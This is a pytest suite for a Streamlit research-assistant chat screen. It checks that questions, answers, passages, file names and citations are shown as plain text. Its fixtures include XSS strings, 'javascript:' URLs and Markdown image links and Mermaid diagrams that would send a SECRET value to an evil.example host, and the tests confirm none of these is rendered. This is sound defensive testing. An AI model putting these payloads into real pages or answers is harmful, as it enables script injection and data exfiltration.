"""The screen, run with Streamlit's own test tool against a stand-in for the API."""

import re
import threading
import time
from collections.abc import Callable, Iterator
from functools import partial
from html import escape
from pathlib import Path
from typing import Any

import pytest
import streamlit as st
from streamlit.delta_generator import DeltaGenerator
from streamlit.testing.v1 import AppTest, app_test
from stub_api import COMMENT, StubApi, event, json_reply, stream_reply

SCREEN = Path(__file__).parents[2] / "ui" / "app.py"

DOCUMENT = {
    "id": "1",
    "filename": "paper.pdf",
    "status": "ready",
    "page_count": 2,
    "error": None,
    "size_bytes": 10,
}


@pytest.fixture
def api(monkeypatch: pytest.MonkeyPatch) -> Iterator[StubApi]:
    stub = StubApi()
    monkeypatch.setenv("API_URL", stub.url)
    yield stub
    stub.stop()


def open_screen(email: str | None = "reader@example.com") -> AppTest:
    """The screen, with that person already signed in (None: nobody is)."""
    app = AppTest.from_file(str(SCREEN), default_timeout=30)
    if email is not None:
        app.session_state["token"] = f"token:{email}"
        app.session_state["email"] = email
    return app.run()


def add_button(app: AppTest) -> Any:
    """The button that adds the chosen file; the one that signs out is another."""
    found = [b for b in app.sidebar.button if b.key == "add-button"]
    return found[0] if found else None


def ask(app: AppTest, question: str) -> AppTest:
    app.chat_input[0].set_value(question).run()
    return app


def texts(app: AppTest) -> list[str]:
    """Everything shown with st.text (no Markdown): the main page, the sidebar and the passages."""
    return [element.value for element in app.get("text")]


def markdown_texts(app: AppTest) -> list[str]:
    """Everything shown through an element that reads Markdown (apart from the headings)."""
    found = [m.value for m in app.markdown]
    for kind in ("caption", "info", "error", "success", "warning", "exception"):
        found += [element.value for element in app.get(kind)]
    return found


def test_the_first_screen_invites_the_person_to_add_a_document(api: StubApi):
    app = open_screen()
    assert not app.exception
    assert app.title[0].value == "Research Assistant"
    assert [h.value for h in app.sidebar.header] == ["Your documents"]
    assert [i.value for i in app.info] == [
        "Add a document in the sidebar first, then ask about it."
    ]
    assert "No documents yet." in texts(app)


def test_documents_are_listed_with_their_pages_and_state(api: StubApi):
    api.documents += [
        DOCUMENT,
        {**DOCUMENT, "id": "2", "filename": "bad.pdf", "status": "failed", "page_count": None}
        | {"error": "No text found."},
    ]
    app = open_screen()
    listed = [t for t in texts(app) if not t.startswith("Signed in as")]
    assert listed == ["paper.pdf\n2 pages, ready", "bad.pdf\nfailed: No text found."]
    assert not app.info  # there are documents, so no invitation


def test_a_note_about_a_document_that_is_ready_is_shown_with_it(api: StubApi):
    api.documents += [
        {**DOCUMENT, "note": "Tables may be incomplete."},
        {**DOCUMENT, "id": "2", "filename": "plain.txt", "page_count": None, "note": None},
    ]
    listed = [t for t in texts(open_screen()) if not t.startswith("Signed in as")]
    assert listed == ["paper.pdf\n2 pages, ready. Tables may be incomplete.", "plain.txt\nready"]


def test_a_one_page_file_says_page_and_a_failure_without_a_reason_says_nothing_odd(api: StubApi):
    api.documents += [
        {**DOCUMENT, "id": "1", "filename": "one.pdf", "page_count": 1},
        {**DOCUMENT, "id": "2", "filename": "odd.pdf", "status": "failed", "error": None},
    ]
    listed = "\n".join(texts(open_screen()))
    assert "one.pdf\n1 page, ready" in listed and "1 pages" not in listed
    assert "None" not in listed and "odd.pdf\nfailed: it could not be read" in listed


def test_a_question_gets_an_answer_with_the_page_it_comes_from(api: StubApi):
    api.documents.append(DOCUMENT)
    app = ask(open_screen(), "What dropout rate was used?")
    assert not app.exception and not app.error
    shown = texts(app)
    assert "What dropout rate was used?" in shown
    assert [m.value for m in app.markdown] == ["The dropout rate was 0.1 [1]."]
    assert "[1] paper.pdf, page 2" in shown
    assert [e.label for e in app.expander] == ["Show the passage"]
    assert "We used a dropout rate of 0.1 during training." in shown
    assert [m.name for m in app.chat_message] == ["user", "assistant"]


def test_the_next_question_stays_in_the_same_chat(api: StubApi):
    app = ask(open_screen(), "First?")
    ask(app, "Second?")
    assert [r.path for r in api.requests if r.method == "POST"].count("/chats") == 1
    assert [m.name for m in app.chat_message] == ["user", "assistant", "user", "assistant"]


def test_a_question_with_no_documents_is_still_sent_and_answered(api: StubApi):
    app = ask(open_screen(), "Anything?")
    assert not app.exception and not app.error
    assert "The dropout rate was 0.1 [1]." in markdown_texts(app)


# Text a person must see exactly as it is written, in an answer, a passage or a file name.
AWKWARD = [
    "Settings\n\n    learning_rate: 0.1\n    epochs: 5",  # an indented block after a blank line
    "Settings\n\n\tlearning_rate: 0.1",  # and with a tab
    "def f(x):\n\n    return x * 2  # *not bold*",
    "write to me-@evil.example or me.@evil.example or me+@evil.example",
    "a -- b, a -> b, a <= b, a ~= b, (c), (tm), 1/2, ...",
    "See http://evil.example/a?d=1 and HTTPS://evil.example and www.evil.example",
    "![chart](http://evil.example/p.png?d=SECRET)",
    "[click here](http://evil.example)",
    "# Heading\n> quote\n- item\n1. first\n**bold** _it_ `code` ~~gone~~ $x$ :smile:",
    "<img src=x onerror=alert(1)> <script>alert(1)</script> &amp; <b>b</b>",
]


@pytest.mark.parametrize("written", AWKWARD)
def test_a_question_a_passage_and_a_file_name_are_shown_exactly_as_written(
    api: StubApi, written: str
):
    api.documents.append({**DOCUMENT, "filename": written})
    api.passage = written
    app = ask(open_screen(), written)
    shown = texts(app)
    assert f"{written}\n2 pages, ready" in shown  # the sidebar
    assert shown.count(written) >= 2  # the question and the passage
    assert f"[1] {written}, page 2" in shown  # the citation
    assert not [m for m in markdown_texts(app) if "evil" in m or "SECRET" in m]


def test_an_api_that_is_down_is_explained_on_the_screen(api: StubApi):
    api.stop()
    app = open_screen()
    assert not app.exception
    assert any("not reachable" in t and t.startswith("Error: ") for t in texts(app))
    assert not app.info  # no "add a document" invitation when the list is unknown
    ask(app, "Hello?")
    assert not app.exception
    assert sum("not reachable" in t for t in texts(app)) == 2  # in the sidebar and in the chat


def test_an_error_from_the_api_is_shown_in_its_own_words(api: StubApi):
    api.route(
        "POST",
        r"/chats/[^/]+/messages",
        lambda r: json_reply(503, {"message": "No `language` model is *set up*."}),
    )
    app = ask(open_screen(), "Q?")
    assert "Error: No `language` model is *set up*." in texts(app) and "Q?" in texts(app)
    assert not app.error  # st.error reads Markdown; the message is not given to it


def test_an_answer_that_failed_shows_only_why_and_stays(
    api: StubApi, shown_in_time: list[tuple[str, str]]
):
    def events(reply: dict[str, Any]) -> Iterator[bytes]:
        yield event("token", text="Some words")
        time.sleep(0.15)
        yield event("token", text=" that are drawn")
        reply.update(status="failed", text="No `model` is *set up*.")
        yield event("error", message=reply["text"], retry_after=None)

    api.route(
        "POST", r"/chats/[^/]+/messages", lambda r: stream_reply(events(api.save_question(r)))
    )
    app = ask(open_screen(), "Q?")
    assert ("markdown", "Some words that are drawn") in shown_in_time
    for _ in range(2):  # at once, and from the chat as the API has saved it
        assert texts(app).count("Error: No `model` is *set up*.") == 1
        assert not app.markdown and not app.error  # nor the words that came before
        app.run()


# ---- how an answer is drawn --------------------------------------------------------------------

DIAGRAM = 'flowchart TD\n  A@{ img: "https://evil.example/p.png?d=SECRET" }'
ANSWER = f"""The **rate** was 0.1 [1].

| Model | Rate |
| --- | --- |
| base | 0.1 |

```python title
rate = 0.1  # see [here](http://evil.example)

print(rate)
```
~~~
no language
~~~
Then a diagram:
```mermaid
{DIAGRAM}
```
"""
TEXTS_OF_IT = [
    "The **rate** was 0.1 [1].\n\n| Model | Rate |\n| --- | --- |\n| base | 0.1 |",
    "Then a diagram:",
]
CODE_OF_IT = [
    ("rate = 0.1  # see [here](http://evil.example)\n\nprint(rate)", "python"),
    ("no language", "plaintext"),
    (DIAGRAM, "mermaid"),
]


def drawn(app: AppTest) -> tuple[list[str], list[tuple[str, str]]]:
    """The Markdown and the code on the screen."""
    assert not [m for m in app.markdown if m.allow_html]
    return [m.value for m in app.markdown], [(c.value, c.language) for c in app.code]


def test_an_answer_is_drawn_as_markdown_and_its_code_apart(api: StubApi):
    api.answer_text = ANSWER
    app = ask(open_screen(), "Show me")
    assert drawn(app) == (TEXTS_OF_IT, CODE_OF_IT)
    app.run()  # read again from the API
    assert drawn(app) == (TEXTS_OF_IT, CODE_OF_IT)


@pytest.fixture
def shown_in_time(monkeypatch: pytest.MonkeyPatch) -> list[tuple[str, str]]:
    """What is drawn at the fixed places as text, Markdown or code, in the order of drawing."""
    seen: list[tuple[str, str]] = []

    def watch(kind: str) -> None:
        real = getattr(DeltaGenerator, kind)

        def spy(self: Any, body: Any, *args: Any, **kwargs: Any) -> Any:
            seen.append((kind, body))
            return real(self, body, *args, **kwargs)

        monkeypatch.setattr(DeltaGenerator, kind, spy)

    for kind in ("text", "markdown", "code"):
        watch(kind)
    return seen


def answer_with(api: StubApi, events: Callable[[], Iterator[bytes]]) -> None:
    """The next questions are answered with these events and then with the whole answer."""

    def handler(request: Any) -> Any:
        reply = api.save_question(request)

        def parts() -> Iterator[bytes]:
            yield from events()
            yield api.finish(reply)

        return stream_reply(parts())

    api.route("POST", r"/chats/[^/]+/messages", handler)


def test_code_is_apart_from_the_markdown_also_while_it_is_written(
    api: StubApi, shown_in_time: list[tuple[str, str]]
):
    api.answer_text = ANSWER

    def events() -> Iterator[bytes]:
        for start in range(0, len(ANSWER), 12):
            yield event("token", text=ANSWER[start : start + 12])
            time.sleep(0.11)  # so that each of them is drawn

    answer_with(api, events)
    ask(open_screen(), "Show me")
    texts_so_far = [body for kind, body in shown_in_time if kind == "markdown"]
    code_so_far = [body for kind, body in shown_in_time if kind == "code"]
    assert len(texts_so_far) > 5 and len(code_so_far) > 10
    assert not [t for t in texts_so_far if "evil" in t or "SECRET" in t or "mermaid" in t]


def test_the_screen_says_what_is_going_on_until_the_first_words(
    api: StubApi, shown_in_time: list[tuple[str, str]]
):
    def events() -> Iterator[bytes]:
        yield COMMENT
        yield event("tool", name="search_documents", state="started")
        yield event("tool", name="search_documents", state="finished")
        yield event("tool", name="web_search", state="started")
        yield event("tool", name="something_new", state="started")
        yield event("tool", name="summarize_documents", state="started")
        yield event("waiting", seconds=12)
        yield event("waiting", seconds=1)
        yield event("progress", percent=40, note="Reading *section* 2")
        yield event("token", text="Never seen")

    answer_with(api, events)
    app = ask(open_screen(), "Q?")
    said = [body for kind, body in shown_in_time if kind == "text"]
    assert said[0].startswith("Working on it. The first answer")
    assert said[1:] == [
        said[0],  # the comment touches the screen (see the next test)
        "Searching your documents…",
        "Reading what was found…",
        "Searching the web…",
        "Working on it…",
        "Looking for the summary…",
        "The language model's limit is reached. Going on in 12 seconds.",
        "The language model's limit is reached. Going on in 1 second.",
        "Reading *section* 2 (40%)",
    ]
    assert not [t for t in texts(app) if "limit" in t or "section" in t or "Working" in t]
    assert drawn(app)[0] == [api.answer_text]


MANY = 500  # comments: more than are sent before a slow computer notices the first


@pytest.mark.parametrize("words", [0, 3])
def test_a_person_can_go_on_while_an_answer_is_written(
    api: StubApi, monkeypatch: pytest.MonkeyPatch, words: int
):
    """Streamlit stops a run (for another question, "Sign out" or a closed tab) only where the
    script calls one of its functions. A comment line from the API has to be enough for that,
    before the first words and after them, and then the connection is closed."""
    runners: list[Any] = []
    gone, comments = threading.Event(), 0

    class Runner(app_test.LocalScriptRunner):
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            super().__init__(*args, **kwargs)
            runners.append(self)

    def events() -> Iterator[bytes]:
        nonlocal comments
        for _ in range(words):
            yield event("token", text="word ")
            time.sleep(0.15)  # so that all of them but the first are drawn before the comments
        runners[-1].request_stop()  # what Streamlit does when the tab is closed
        try:
            while comments < MANY:
                comments += 1
                yield COMMENT
                time.sleep(0.02)
        finally:
            gone.set()

    monkeypatch.setattr(app_test, "LocalScriptRunner", Runner)
    answer_with(api, events)
    app = ask(open_screen(), "Q?")
    assert gone.wait(20) and comments < MANY
    assert api.answer_text not in markdown_texts(app)


def test_many_words_at_once_are_drawn_about_ten_times_a_second(
    api: StubApi, shown_in_time: list[tuple[str, str]]
):
    def events() -> Iterator[bytes]:
        for _ in range(400):
            yield event("token", text="word ")
            time.sleep(0.001)

    answer_with(api, events)
    app = open_screen()
    started = time.monotonic()
    ask(app, "Q?")
    seconds = time.monotonic() - started
    drawings = [body for kind, body in shown_in_time if kind == "markdown"]
    assert 2 <= len(drawings) <= seconds * 10 + 2
    assert drawings[-1] == api.answer_text


# ---- the chat, as the API has it ---------------------------------------------------------------


def open_chat(api: StubApi, *messages: dict[str, Any]) -> AppTest:
    """The screen in a chat with these messages."""
    api.chats["c1"] = list(messages)
    app = open_screen()
    app.session_state["chat_id"] = "c1"
    return app.run()


def test_every_run_draws_the_chat_that_the_api_has_now(api: StubApi):
    api.documents.append(DOCUMENT)
    app = ask(open_screen(), "First?")
    ask(app, "Second?")
    assert drawn(app)[0] == [api.answer_text] * 2  # the second does not replace the first
    assert texts(app).count(api.passage) == 2
    for message in api.chats[app.session_state["chat_id"]]:
        for source in message["sources"]:
            source["excerpt"] = None  # the document was deleted
    app.run()
    assert api.passage not in texts(app) and texts(app).count("[1] paper.pdf, page 2") == 2


def test_a_chat_that_was_deleted_is_left_and_the_next_question_starts_a_new_one(api: StubApi):
    app = ask(open_screen(), "First?")
    del api.chats[app.session_state["chat_id"]]
    app.run()
    assert "This chat was deleted. Your next question starts a new one." in texts(app)
    assert not app.chat_message and not app.exception
    ask(app, "Second?")
    assert drawn(app)[0] == [api.answer_text] and len(api.chats) == 1
    assert not [t for t in texts(app) if "deleted" in t]


def test_a_chat_that_cannot_be_read_says_why(api: StubApi):
    app = ask(open_screen(), "First?")
    api.route("GET", r"/chats/[^/]+", lambda r: json_reply(503, {"message": "Not *now*."}))
    app.run()
    assert "Error: Not *now*." in texts(app) and not app.exception
    assert "chat_id" in app.session_state  # and it is read again in the next run


def test_replies_that_failed_or_were_stopped_say_so_as_plain_text(api: StubApi):
    app = open_chat(
        api,
        *(api.message("assistant", "failed", written) for written in AWKWARD),
        *(api.message("assistant", "interrupted", written) for written in ["", *AWKWARD]),
    )
    shown = texts(app)
    stopped = "This answer was stopped before it was finished. Ask again to get a whole one."
    assert shown.count(stopped) == len(AWKWARD) + 1
    for written in AWKWARD:
        assert f"Error: {written}" in shown and written in shown
    assert not app.markdown and not app.error


def test_a_reply_that_is_still_being_answered_says_so_until_it_has_ended(
    api: StubApi, monkeypatch: pytest.MonkeyPatch
):
    timers: dict[str, tuple[Any, Callable[[], None]]] = {}
    real = st.fragment

    def spy(*args: Any, **kwargs: Any) -> Any:
        def decorate(function: Any) -> Any:
            def call(*arguments: Any) -> None:
                again = partial(function, *arguments)  # what the timer runs
                timers[function.__name__] = (kwargs.get("run_every"), again)
                real(*args, **kwargs)(function)(*arguments)

            return call

        return decorate

    monkeypatch.setattr(st, "fragment", spy)
    pending = api.message("assistant", "pending", "")
    app = open_chat(api, api.message("user", "done", "Q?"), pending)
    assert "This question is still being answered." in texts(app)
    every, look_again = timers["wait_for"]
    assert every == 2

    whole_runs: list[int] = []
    with monkeypatch.context() as patch:
        patch.setattr(st, "rerun", lambda: whole_runs.append(1))
        look_again()
        assert whole_runs == []
        api.finish(pending)
        look_again()
        assert whole_runs == [1]
        del api.chats["c1"]  # a whole run then says that the chat was deleted
        look_again()
        assert whole_runs == [1, 1]

    timers.clear()
    api.chats["c1"] = [pending]
    app.run()
    assert "This question is still being answered." not in texts(app)
    assert drawn(app)[0] == [api.answer_text] and "wait_for" not in timers


def test_the_reply_that_the_next_question_stopped_says_so_while_that_one_is_answered(
    api: StubApi, shown_in_time: list[tuple[str, str]]
):
    first = api.message("assistant", "pending", "")
    app = open_chat(api, api.message("user", "done", "First?"), first)
    seen_before_the_end: list[bool] = []

    def events() -> Iterator[bytes]:
        first.update(status="interrupted", text="These words")
        for _ in range(12):
            yield COMMENT
            time.sleep(0.25)
        seen_before_the_end.append(("text", "These words") in shown_in_time)

    answer_with(api, events)
    ask(app, "Second?")
    assert seen_before_the_end == [True]
    assert "This question is still being answered." not in texts(app)


# ---- a question that the API has not taken -----------------------------------------------------

MESSAGES = r"/chats/[^/]+/messages"
WHY = "Wait *until* one of them is finished, then ask again."


def refuse(api: StubApi, status: int, before: Callable[[], object] = lambda: None) -> None:
    """The next questions are refused, after ``before`` has been called."""

    def handler(request: Any) -> Any:
        before()
        return json_reply(status, {"message": WHY})

    api.route("POST", MESSAGES, handler)


def hang_up(request: Any) -> Any:
    raise ConnectionError  # the stand-in then closes the connection without an answer


def last_two(app: AppTest) -> list[tuple[str, list[str]]]:
    """Who says what in the last two messages on the screen."""
    return [(m.name, [t.value for t in m.get("text")]) for m in app.chat_message[-2:]]


def refused(question: str, why: str = WHY) -> list[tuple[str, list[str]]]:
    return [("user", [question]), ("assistant", [f"Error: {why}"])]


def test_a_refused_question_stays_with_the_reason_until_the_next_one_is_asked(api: StubApi):
    """Also when an earlier reply ends in this moment: then the whole screen is drawn again."""
    api.documents.append(DOCUMENT)
    first = api.message("assistant", "pending", "")
    app = open_chat(api, api.message("user", "done", "First?"), first)
    refuse(api, 429, lambda: first.update(status="interrupted", text="These words"))
    ask(app, "Second?")
    assert "These words" in texts(app)  # so there was a whole run after the refusal
    assert last_two(app) == refused("Second?")
    app.button(key="delete-1").click().run()  # a click elsewhere
    assert "Delete paper.pdf? This cannot be undone." in texts(app)
    assert last_two(app) == refused("Second?")
    ask(app, "Third?")  # refused as well
    assert last_two(app) == refused("Third?") and "Second?" not in texts(app)
    answer_with(api, lambda: iter(()))
    ask(app, "Fourth?")
    for _ in range(2):
        assert drawn(app)[0] == [api.answer_text]
        assert "Fourth?" in texts(app) and "Third?" not in texts(app)
        assert not [t for t in texts(app) if WHY in t]
        app.run()


@pytest.mark.parametrize("how", ["422", "429", "503", "chat deleted", "no new chat", "API away"])
def test_every_way_to_be_refused_leaves_the_question_on_the_screen(api: StubApi, how: str):
    app, why = open_chat(api, api.message("user", "done", "Q?")), WHY
    if how == "chat deleted":
        refuse(api, 404, api.chats.clear)
    elif how == "no new chat":
        del app.session_state["chat_id"]
        api.route("POST", "/chats", lambda r: json_reply(503, {"message": WHY}))
    elif how == "API away":
        app.run()
        api.stop()
        why = f"The API at {api.url} is not reachable. Start it, then try again."
    else:
        refuse(api, int(how))
    ask(app, "Q?")  # the same words as before, and yet another question
    assert last_two(app) == refused("Q?", why)
    app.run()
    assert last_two(app) == refused("Q?", why) and not app.exception


def test_signing_out_clears_a_refused_question(api: StubApi):
    refuse(api, 429)
    app = ask(open_screen(), "Private?")
    app.button(key="sign-out-button").click().run()
    assert not app.chat_message and kept_state(app) == []
    app.session_state["token"], app.session_state["email"] = "token:ben@example.com", "ben"
    app.run()
    assert not app.chat_message and "Private?" not in texts(app)


@pytest.mark.parametrize("how", ["at once", "after words", "without an end", "before an answer"])
def test_a_question_that_the_api_has_saved_is_shown_once(api: StubApi, how: str):
    """It is in the chat, with its reply."""

    def handler(request: Any) -> Any:
        reply = api.save_question(request)
        reply.update(status="failed", text=WHY)
        if how == "before an answer":
            return hang_up(request)
        parts = [] if how == "at once" else [event("token", text="Some words")]
        if how != "without an end":
            parts.append(event("error", message=WHY, retry_after=None))
        return stream_reply(iter(parts))

    api.route("POST", MESSAGES, handler)
    app = ask(open_screen(), " Q? ")
    assert len(app.chat_message) == 2 and not app.exception
    app.run()
    assert last_two(app) == refused("Q?") and len(app.chat_message) == 2


@pytest.mark.parametrize("known", ["at once", "from the chat"])
def test_a_saved_question_goes_with_its_chat(api: StubApi, known: str):
    """The session keeps only what the API has never saved. With "from the chat" the connection
    ended too early, and only the next look at the chat tells that the question is in it."""

    def handler(request: Any) -> Any:
        api.save_question(request).update(status="interrupted")
        if known == "from the chat":
            return hang_up(request)
        return stream_reply(iter([event("error", message=WHY)]))

    api.route("POST", MESSAGES, handler)
    app = ask(open_screen(), "Q?")
    if known == "from the chat":
        app.run()
    assert len(app.chat_message) == 2
    api.chats.clear()
    app.run()
    assert "This chat was deleted. Your next question starts a new one." in texts(app)
    assert not app.chat_message


@pytest.mark.parametrize("readable", [True, False])
def test_a_question_that_was_lost_on_the_way_is_not_taken_for_an_earlier_one(
    api: StubApi, readable: bool
):
    """The connection ended, and the chat has the same question from before. With False the chat
    could not be read when the question was asked, so the screen did not know what is in it."""
    app = open_chat(api, api.message("user", "done", "Go on"), api.message("assistant", "done", ""))
    api.route("POST", MESSAGES, hang_up)
    away = not readable

    def chat(request: Any) -> Any:
        return json_reply(503, {"message": "Not now."}) if away else api._chat(request)

    api.route("GET", r"/chats/[^/]+", chat)
    ask(app, "Go on")
    away = False
    app.run()
    lost = f"The connection to the API at {api.url} was lost. Try again."
    assert last_two(app) == refused("Go on", lost) and texts(app).count("Go on") == 2


def test_a_refusal_that_comes_after_a_click_elsewhere_is_not_lost(
    api: StubApi, monkeypatch: pytest.MonkeyPatch
):
    """Streamlit then stops the run at the next of its functions, before the reason is drawn."""
    runners: list[Any] = []

    class Runner(app_test.LocalScriptRunner):
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            super().__init__(*args, **kwargs)
            runners.append(self)

    monkeypatch.setattr(app_test, "LocalScriptRunner", Runner)
    refuse(api, 429, lambda: runners[-1].request_stop())
    app = ask(open_screen(), "Q?")
    assert not [t for t in texts(app) if WHY in t]
    app.run()
    assert last_two(app) == refused("Q?")


class FakeUpload:
    def __init__(self, name: str, data: bytes) -> None:
        self.name = name
        self._data = data

    def getvalue(self) -> bytes:
        return self._data


@pytest.fixture
def choose_file(monkeypatch: pytest.MonkeyPatch) -> Callable[[FakeUpload | None], None]:
    """AppTest cannot pick a file in the file chooser, so the chooser is replaced."""
    chosen: list[FakeUpload | None] = [None]

    def fake_file_uploader(*args: Any, **kwargs: Any) -> FakeUpload | None:
        return chosen[0]

    monkeypatch.setattr(st, "file_uploader", fake_file_uploader)
    return lambda upload: chosen.__setitem__(0, upload)


def test_a_chosen_file_is_added_only_when_the_button_is_pressed(
    api: StubApi, choose_file: Callable[[FakeUpload | None], None]
):
    app = open_screen()
    assert add_button(app) is None  # nothing chosen, nothing to press
    choose_file(FakeUpload("notes.txt", b"hello"))
    app.run()
    assert api.documents == []  # choosing is not enough
    add_button(app).click().run()
    assert [d["filename"] for d in api.documents] == ["notes.txt"]
    assert "Added notes.txt." in texts(app)
    assert "notes.txt\n2 pages, ready" in texts(app)
    assert not app.info


def test_a_file_the_api_refuses_shows_its_reason(
    api: StubApi, choose_file: Callable[[FakeUpload | None], None]
):
    api.route("POST", "/documents", lambda r: json_reply(415, {"message": "Not *supported*."}))
    choose_file(FakeUpload("a.bin", b"\x00"))
    app = open_screen()
    add_button(app).click().run()
    assert "Error: Not *supported*." in [t.value for t in app.sidebar.get("text")]
    assert not app.exception


def test_a_file_that_could_not_be_read_shows_why(
    api: StubApi, choose_file: Callable[[FakeUpload | None], None]
):
    failed = {**DOCUMENT, "filename": "scan.pdf", "status": "failed", "error": "No text found."}
    api.route("POST", "/documents", lambda r: json_reply(200, failed))
    choose_file(FakeUpload("scan.pdf", b"%PDF"))
    app = open_screen()
    add_button(app).click().run()
    assert "Error: scan.pdf could not be used: No text found." in texts(app)
    failed["error"] = None
    add_button(app).click().run()
    assert "Error: scan.pdf could not be used: it could not be read" in texts(app)


def layout(block: Any) -> list[str]:
    return [element.type for element in block.children.values()]


def test_the_places_that_come_and_go_stay_where_they_are(
    api: StubApi, choose_file: Callable[[FakeUpload | None], None]
):
    """While a slow answer is made, Streamlit keeps the elements of the last run that the new
    run has not reached yet. That only looks right when nothing above the list changes place."""
    choose_file(FakeUpload("notes.txt", b"hello"))
    app = open_screen()
    before_sidebar = layout(app.sidebar)
    assert "info" in layout(app.main)  # the hint is shown
    hint_position = layout(app.main).index("info")
    add_button(app).click().run()  # the run with the notice "Added notes.txt."
    with_notice = layout(app.sidebar)
    choose_file(None)
    ask(app, "Q?")  # the run in which the notice is gone and the model works
    without_notice = layout(app.sidebar)
    assert len(before_sidebar) == len(with_notice) == len(without_notice)
    assert layout(app.main)[hint_position] == "empty"  # the hint's own place, now empty
    assert layout(app.main)[:hint_position] == ["title", "caption"]


@pytest.mark.parametrize(
    ("pages", "line"),
    [
        ((2, 2), "[1] paper.pdf, page 2"),
        ((1, 2), "[1] paper.pdf, pages 1-2"),
        ((None, None), "[1] paper.pdf"),
    ],
)
def test_the_citation_names_the_pages_and_nothing_for_a_file_without_pages(
    api: StubApi, pages: tuple[int | None, int | None], line: str
):
    api.documents.append(DOCUMENT)
    api.pages = pages
    assert line in texts(ask(open_screen(), "Q?"))


@pytest.mark.parametrize(
    ("pages", "section", "label", "line"),
    [
        ((8, 8), "Results", "Table 3", "[1] paper.pdf, page 8, Table 3"),
        ((None, None), "Results > Sales", "Table 3", "[1] paper.pdf, Results > Sales, Table 3"),
        ((None, None), "Paragraph 12", None, "[1] paper.pdf, Paragraph 12"),
        ((None, None), "Results", "Table in Results", "[1] paper.pdf, Table in Results"),
        ((None, None), "1", "Table 1", "[1] paper.pdf, 1, Table 1"),
        ((8, 8), "Results", "Table on page 8", "[1] paper.pdf, Table on page 8"),
        ((8, 8), "Results", None, "[1] paper.pdf, page 8"),
        ((None, None), None, "Table", "[1] paper.pdf, Table"),
        (
            (None, None),
            "![x](http://evil.example)",
            None,
            "[1] paper.pdf, ![x](http://evil.example)",
        ),
    ],
)
def test_a_source_names_its_place_once_and_as_plain_text(
    api: StubApi,
    pages: tuple[int | None, int | None],
    section: str | None,
    label: str | None,
    line: str,
):
    api.documents.append(DOCUMENT)
    api.pages, api.section, api.label = pages, section, label
    app = ask(open_screen(), "Where?")
    assert line in texts(app)
    assert not [m for m in markdown_texts(app) if "evil" in m]


@pytest.mark.parametrize("address", ["https://web.example/a?b=1", "http://web.example"])
def test_a_web_source_has_a_button_that_opens_its_page(api: StubApi, address: str):
    api.documents.append({**DOCUMENT, "filename": "The *title* [of](http://evil.example) it"})
    api.pages, api.web_address = (None, None), address
    app = ask(open_screen(), "Where?")
    assert "[1] The *title* [of](http://evil.example) it" in texts(app)
    [button] = app.get("link_button")
    assert (button.proto.label, button.proto.url) == ("Open the page", address)
    assert not [m for m in markdown_texts(app) if "example" in m]


@pytest.mark.parametrize(
    "address", ["javascript:alert(1)", "data:text/html,x", "//web.example", ""]
)
def test_an_address_that_is_not_of_the_web_has_no_button(api: StubApi, address: str):
    api.documents.append(DOCUMENT)
    api.web_address = address
    app = ask(open_screen(), "Where?")
    assert "[1] paper.pdf, page 2" in texts(app) and not app.get("link_button")


# ---- a passage of a table --------------------------------------------------------------------

TABLE_PASSAGE = (
    "Table 3: Results by model\n\n| Model | Score |\n| --- | --- |\n"
    "| base \\| small | 25.8 |\n|  | 26.4 |"
)


def html(app: AppTest) -> list[str]:
    return [element.proto.body for element in app.get("html")]


def ask_about_a_table(api: StubApi, passage: str) -> AppTest:
    api.documents.append(DOCUMENT)
    api.label, api.passage = "Table 3", passage
    return ask(open_screen(), "Which model scored highest?")


def test_a_table_passage_is_named_by_its_label_and_shown_as_a_table(api: StubApi):
    app = ask_about_a_table(api, TABLE_PASSAGE)
    assert "[1] paper.pdf, page 2, Table 3" in texts(app)
    assert "Table 3: Results by model" in texts(app)  # the caption, as plain text
    (table,) = html(app)
    assert "<tr><th>Model</th><th>Score</th></tr>" in table
    assert "<tr><td>base | small</td><td>25.8</td></tr><tr><td></td><td>26.4</td></tr>" in table
    assert TABLE_PASSAGE not in texts(app)


@pytest.mark.parametrize("written", [w for w in AWKWARD if "\n" not in w])
def test_nothing_in_a_cell_becomes_a_link_an_image_or_html(api: StubApi, written: str):
    cell = written.replace("|", "\\|")
    app = ask_about_a_table(api, f"| {cell} |\n| --- |\n| {cell} |")
    (table,) = html(app)
    escaped = escape(written)
    assert f"<th>{escaped}</th>" in table and f"<td>{escaped}</td>" in table
    assert not re.search(r"<(?!/?(?:table|thead|tbody|tr|th|td|style)\b)", table)  # our tags only
    assert not [m for m in markdown_texts(app) if "evil" in m or "SECRET" in m]


def test_a_table_without_a_header_row_has_no_empty_head(api: StubApi):
    (table,) = html(ask_about_a_table(api, "|  |  |\n| --- | --- |\n| a | 1 |"))
    assert "<th>" not in table and "<td>a</td><td>1</td>" in table


def test_a_passage_with_a_label_that_is_no_table_is_plain_text(api: StubApi):
    app = ask_about_a_table(api, "Just words | with a pipe.")
    assert "Just words | with a pipe." in texts(app) and not html(app)


def test_a_passage_without_a_label_is_plain_text_even_when_it_looks_like_a_table(api: StubApi):
    api.documents.append(DOCUMENT)
    api.passage = "| a |\n| --- |\n| b |"
    app = ask(open_screen(), "What?")
    assert api.passage in texts(app) and not html(app)


# ---- accounts --------------------------------------------------------------------------------


def kept_state(app: AppTest) -> list[str]:
    """What the screen remembers about the person, apart from the boxes of the sign-in form."""
    return sorted(k for k in app.session_state.keys() if not k.endswith(("-field", "-button")))


def fill_in(app: AppTest, email: str, password: str, button: str) -> AppTest:
    app.text_input(key="email-field").set_value(email)
    app.text_input(key="password-field").set_value(password)
    app.button(key=button).click()
    return app.run()


def test_nobody_signed_in_sees_only_the_sign_in_form(api: StubApi):
    app = open_screen(None)
    assert not app.exception
    assert [b.label for b in app.button] == ["Sign in", "Create account"]
    assert app.text_input(key="password-field").proto.type == 1  # typing is not shown
    assert not app.sidebar.header and not app.chat_input and not app.file_uploader
    assert api.requests == []  # nothing is asked of the API before sign-in


def test_an_account_can_be_made_and_signs_in_at_once(api: StubApi):
    api.documents_of["ann@example.com"] = [DOCUMENT]
    app = fill_in(
        open_screen(None), " Ann@Example.com", "correct horse battery", "create-account-button"
    )
    assert not app.exception and not app.error
    assert app.session_state["email"] == "ann@example.com"
    assert "Signed in as ann@example.com" in texts(app)
    assert "paper.pdf\n2 pages, ready" in texts(app)
    assert not app.text_input  # the form is gone


def test_signing_in_with_a_wrong_password_shows_the_reason_and_stays_on_the_form(api: StubApi):
    api.accounts["ann@example.com"] = "correct horse battery"
    app = fill_in(open_screen(None), "ann@example.com", "not the password", "sign-in-button")
